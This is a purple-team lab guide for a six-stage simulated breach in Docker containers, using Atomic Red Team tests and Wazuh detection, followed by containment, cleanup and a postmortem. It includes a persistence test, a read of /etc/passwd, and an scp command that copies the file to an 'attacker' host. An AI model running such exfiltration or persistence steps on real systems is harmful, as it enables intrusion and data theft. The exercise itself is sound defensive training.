# Capstone — A Full Breach, End to End

Detect a six-stage attack, run the incident response playbook,
and write the incident report and postmortem.

> **Purpose:** everything in this repo, in one exercise. You are
> the attacker and the defender, the breach is real, and the clock
> is running.

| Time | Level | You need first |
| --- | --- | --- |
| About 3 hours | Intermediate | Labs 00–06 — the stack, the rules, the playbook |

## The scenario

Someone is on the victim. You do not know who, and you do not
know how long they have been there. What you have is the attack
chain below — six stages, each one a real Atomic Red Team test,
each one leaving evidence in Wazuh. Your job is to detect each
stage, contain the host, eradicate the foothold, recover, and
write it up.

Run the stages in order, one at a time, and after each stage,
stop and do the defender's job: find the evidence in the
dashboard, write a triage note for it, and update your timeline.
Do not run all six stages and then look — that is not how an
incident works, and it is not how you learn to see one.

## The attack chain

| Stage | Technique | Test | What to look for |
| --- | --- | --- | --- |
| 1. Recon | T1082 System Information Discovery | T1082-1 "List OS Information" | Almost nothing — discovery is the blind spot from Lab 03. Note what is missing. |
| 2. Recon | T1016 System Network Configuration Discovery | T1016-1 "System Network Configuration Discovery" | Network commands in the system log; `netstat` and `ip addr` output in `/tmp`. |
| 3. Execution | T1059.004 Unix Shell | T1059.004-1 "Create and Execute Bash Shell Script" | A new script file under `/tmp`, and a new process. |
| 4. Persistence | T1543.002 Systemd Service | T1543.002-1 "Create Systemd Service" | FIM alert for the new unit file, and your custom rule 100002. |
| 5. Credential access | T1003.008 /etc/passwd and /etc/shadow | T1003.008-1 "Access /etc/passwd (Local)" | The read itself is invisible; the `cat` leaves no auth event. Note what is missing. |
| 6. Exfiltration | T1105 Ingress Tool Transfer | T1105 scp pull — copy `/etc/passwd` to the attacker | An SSH connection from the victim to the attacker, and the `scp` process. |

Run each stage from inside the victim, as the analyst user:

```bash
# Stage 1
docker exec -u analyst victim pwsh -NoProfile -Command "Import-Module Invoke-AtomicRedTeam; Invoke-AtomicTest T1082 -TestNumbers 1"
# Stage 2
docker exec -u analyst victim pwsh -NoProfile -Command "Import-Module Invoke-AtomicRedTeam; Invoke-AtomicTest T1016 -TestNumbers 1"
# Stage 3
docker exec -u analyst victim pwsh -NoProfile -Command "Import-Module Invoke-AtomicRedTeam; Invoke-AtomicTest T1059.004 -TestNumbers 1"
# Stage 4
docker exec -u analyst victim pwsh -NoProfile -Command "Import-Module Invoke-AtomicRedTeam; Invoke-AtomicTest T1543.002 -TestNumbers 1"
# Stage 5
docker exec -u analyst victim pwsh -NoProfile -Command "Import-Module Invoke-AtomicRedTeam; Invoke-AtomicTest T1003.008 -TestNumbers 1"
# Stage 6 — copy the file the attacker stole to the attacker container
docker exec -u analyst victim scp -o StrictHostKeyChecking=no -i ~/.ssh/id_ed25519 /etc/passwd attacker@attacker:/home/attacker/stolen-passwd
```

Two notes on stage 6. First, the `scp` command is the lab's
stand-in for the Atomic Red Team T1105 test "scp remote file copy
(pull)" (GUID `b9d22b9a-9778-4426-abf0-568ea64e9c33`) — that test
needs a remote host with an SSH server and a key pair, which is
exactly what the attacker container and the key from Lab 00
provide. The command above is the test, run by hand, because the
test's own parameters point at a remote host you would have to
configure inside the test definition. Second, `/etc/passwd` is
world-readable and contains no secrets — it is the file the
T1003.008 test already read in stage 5. Nothing sensitive leaves
the lab.

## Steps

### 1. Detect each stage

After each stage, find the evidence — or record its absence. Fill
in this table as you go:

| Stage | Technique | Detected? | How (rule ID / query) | If not, why not |
| --- | --- | --- | --- | --- |
| 1 | T1082 | | | |
| 2 | T1016 | | | |
| 3 | T1059.004 | | | |
| 4 | T1543.002 | | | |
| 5 | T1003.008 | | | |
| 6 | T1105 | | | |

The honest gaps are the point. Stages 1 and 5 are designed to be
nearly invisible — if your table claims you detected them with a
rule that does not exist, you have not detected them, you have
invented a detection.

### 2. Contain

Once stage 4 has fired — the persistence stage is the moment the
incident becomes real, because the attacker now survives a
reboot — contain the host, exactly as in Lab 06. First force the
FIM scan, so the detection is confirmed before you isolate (the
default scan interval is 12 hours; a scan runs on agent start):

```bash
docker exec victim systemctl restart wazuh-agent
```

```bash
docker network disconnect assumebreach victim
```

### 3. Eradicate

Remove every foothold, using the tests' own cleanup commands:

```bash
docker exec -u analyst victim pwsh -NoProfile -Command "Import-Module Invoke-AtomicRedTeam; Invoke-AtomicTest T1082 -TestNumbers 1 -Cleanup; Invoke-AtomicTest T1016 -TestNumbers 1 -Cleanup; Invoke-AtomicTest T1059.004 -TestNumbers 1 -Cleanup; Invoke-AtomicTest T1543.002 -TestNumbers 1 -Cleanup; Invoke-AtomicTest T1003.008 -TestNumbers 1 -Cleanup"
docker exec victim rm -f /tmp/T1082.txt /tmp/T1003.008.txt /tmp/loot.txt
```

Verify by hand: the systemd unit file is gone, the service is
gone, and the artefacts in `/tmp` are gone. Then remove the
stolen file from the attacker — it is evidence, and in a real
incident it would be preserved, not deleted; here, note its
existence in your report and then remove it, because the lab is
over:

```bash
docker exec attacker rm /home/attacker/stolen-passwd
```

### 4. Recover

```bash
docker network connect assumebreach victim
docker exec victim systemctl is-system-running
```

Check the dashboard: the agent is Active, and no new alerts for
the persistence rule have appeared. Watch for ten minutes.

### 5. Write it up

Fill in the incident report and the postmortem from Lab 06 for
this breach — all six stages, the timeline, the detection gaps,
and the changes. The postmortem should name at least two
concrete changes, and at least one of them should close a gap
you found in stage 1 or stage 5: the stages you could not see.

## Expected output

- A completed detection table for all six stages, including the
  stages you could not detect and why.
- The victim contained, eradicated, and recovered — in that
  order, verified by hand.
- A completed incident report covering all six stages.
- A completed postmortem naming at least two concrete changes,
  one of which closes a detection gap from stage 1 or stage 5.

## Check your work

- [ ] Every stage has a row in the detection table, including the
      ones with no detection.
- [ ] Rule 100002 fired for stage 4, and you can point to the
      alert.
- [ ] The victim was isolated before any cleanup ran.
- [ ] The systemd unit, the service, and the `/tmp` artefacts are
      all gone, verified by hand.
- [ ] The agent is Active again after recovery, with no new
      persistence alerts in ten minutes.
- [ ] The incident report covers all six stages, and the
      postmortem names two concrete changes, one closing a gap.

## Gotchas

- **Do not run the stages back to back.** The exercise is
  detecting each stage as it happens. Running all six at once
  turns it into a log-reading exercise, and you will miss the
  part where you learn to notice.
- **Stages 1 and 5 are supposed to be hard.** If you cannot see
  them, that is the finding — not a failure. The postmortem is
  where you fix it.
- **Stage 6 needs the SSH key.** If `scp` fails with a permission
  error, the key from Lab 00 is missing or has the wrong
  permissions — check `~/.ssh/id_ed25519` inside the victim and
  re-run `generate-ssh-key.sh` if you need to.
- **The attacker container is evidence, not a toy.** In a real
  incident the stolen file would be preserved for the
  investigation. In the lab, note it in the report, then remove
  it — and say in the report that you removed it.
